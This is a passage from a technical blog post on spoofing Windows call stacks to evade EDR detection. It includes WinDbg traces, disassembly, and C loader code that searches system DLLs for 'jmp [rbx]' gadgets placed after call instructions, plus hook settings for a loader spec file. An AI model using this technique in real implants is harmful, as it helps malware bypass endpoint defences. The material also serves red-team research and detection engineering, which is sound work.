05 0000006f`303fec30 00000000`00000000     ntdll!RtlUserThreadStart+0x2c
```

LoadLibraryA legitimately calls LoadLibraryExW, which in turn calls LdrLoadDll. Frames 00, 01, and 02 are therefore legitimate; frame 03 is the gadget; and frames 04 and 05 are fake.

The return address for _LdrLoadDll_ is **00007ffb`26d62ac6**, which resolves to _LoadLibraryExW+0xe6_; the return address for _LoadLibraryExW_ is **00007ffb`26e453dd**, which resolves to _LoadLibraryA+0x8d_; and the return address for _LoadLibraryA_ is **00007ffb`26eb3caa**, which resolves to _GetConsoleAliasInternal+0xda_ - the gadget frame.

Disassembling LoadLibraryExW shows that the instruction right before LdrLoadDll's return address is the `call` instruction to LdrLoadDll (i.e. LoadLibraryExW called LdrLoadDll, so LdrLoadDll will return to the instruction right after the call instruction).

```
0:000> uf KernelBase!LoadLibraryExW
[...snip...]

00007ffb`26d62abf 48ff15e20c2800  call    qword ptr [KERNELBASE!_imp_LdrLoadDll (00007ffb`26fe37a8)]
00007ffb`26d62ac6 0f1f440000      nop     dword ptr [rax+rax]
```

And the instruction right before LoadLibraryExW's return address is the call that LoadLibraryA makes to LoadLibraryExW.

```
0:000> uf KernelBase!LoadLibraryA
[...snip...]

00007ffb`26e453d8 e803d6f1ff      call    KERNELBASE!LoadLibraryExW (00007ffb`26d629e0)
00007ffb`26e453dd 488d4c2420      lea     rcx,[rsp+20h]
```

If we look LoadLibraryA's return address directly, it gets interpreted as `jmp qword ptr [rbx]` - exactly as intended.

However, if we disassemble the function properly, we see that the gadget is actually part of a `cmp edi, 0C0000023h` instruction - 81**ff23**0000c0; and that the instruction before that is a `nop`, not a call.

```
0:002> uf KERNELBASE!GetConsoleAliasInternal
[...snip...]

00007ffb`26eb3ca4 0f1f440000      nop     dword ptr [rax+rax]
00007ffb`26eb3ca9 81ff230000c0    cmp     edi,0C0000023h
00007ffb`26eb3caf 7504            jne     KERNELBASE!GetConsoleAliasInternal+0xe5 (00007ffb`26eb3cb5)
```

Some EDRs will check the instruction that precedes a frame's return address and use the absence of a call instruction as an IoC for call stack spoofing.  We therefore ideally only want to use gadgets that come directly after a call.

Unfortunately, these gadgets are a bit like unicorns - rare.  I [analysed](https://github.com/rasta-mouse/GadgetHunter) over 3000 DLLs in the System32 directory on Windows 11 24H2 and I only found 13 RBX gadgets; 8 RDI gadgets; and 3 RSI gadgets.  Furthermore, none of them exist in a DLL that's loaded into a process by default, like KernelBase.

This leads us to a slight chicken and egg problem because calling LoadLibrary from unbacked memory, or from a sub-optimal spoofed call stack, may get us detected.  But we need to load one of these DLLs to get better gadgets.  A suitable compromise may be to load it using the proxying technique instead.

To leverage one of these modules, change _init_frame_info_ to load the target module:

```c
// frame->Gadget = KERNEL32$GetModuleHandleA ( "KernelBase.dll" );
frame->Gadget = LoadLibraryA ( "dfshim.dll" );
```

However, because we're hooking LoadLibraryA in the loader, calling it again here will result in an infinite loop.  We can prevent this specific instance from being hooked using the `preserve` command in the spec file.

```c
attach "KERNEL32$VirtualAlloc"   "_VirtualAlloc"
attach "KERNEL32$VirtualProtect" "_VirtualProtect"
attach "KERNEL32$LoadLibraryA"   "_LoadLibraryA"

# don't hook LoadLibraryA in init_frame_info
preserve "KERNEL32$LoadLibraryA" "init_frame_info"
```

Finally, update _find_gadget_ to validate that a call instruction exists before the gadget:

```c
/* x64 opcodes are ff 23 */
if ( ( ( PBYTE ) mod_text_section ) [ i ] == 0xFF && ( ( PBYTE ) mod_text_section ) [ i + 1 ] == 0x23 )
{
    /* check for a call before the gadget */
    if ( ( ( PBYTE ) mod_text_section ) [ i - 5 ] == 0xE8 )
    {
        gadget_list [ counter ] = ( PVOID ) ( ( UINT_PTR ) mod_text_section + i );
        counter++;

        if ( counter == 15 ) {
            break;
        }
    }
}
```

The new call stacks are more likely to bypass automated EDR rules, but they certainly look a little weird to the human eye.  This is one reason why good threat hunting is important for defenders.

```
 # Child-SP          RetAddr               Call Site
00 00000004`0afff018 00007ffa`90fbdf4e     KERNELBASE!LoadLibraryA
01 00000004`0afff020 00007ffb`4774e8d7     dfshim!CCSDirect::Initialize+0x37a
02 00000004`0afff160 00007ffb`47d2c53c     KERNEL32!BaseThreadInitThunk+0x17
03 00000004`0afff190 00000000`00000000     ntdll!RtlUserThreadStart+0x2c
```

As a side note, the loader is currently calling _init_frame_info_ for every single API call, which is a little inefficient.  However, instead of calling LoadLibrary multiple times, we can rework the logic to use GetModuleHandle first and only call LoadLibrary once.

```c
PVOID dfshim = KERNEL32$GetModuleHandleA ( "dfshim.dll" );

if ( dfshim != NULL ) {
    frame->Gadget = dfshim;
} else {
    frame->Gadget = LoadLibraryA ( "dfshim.dll" );
}
```
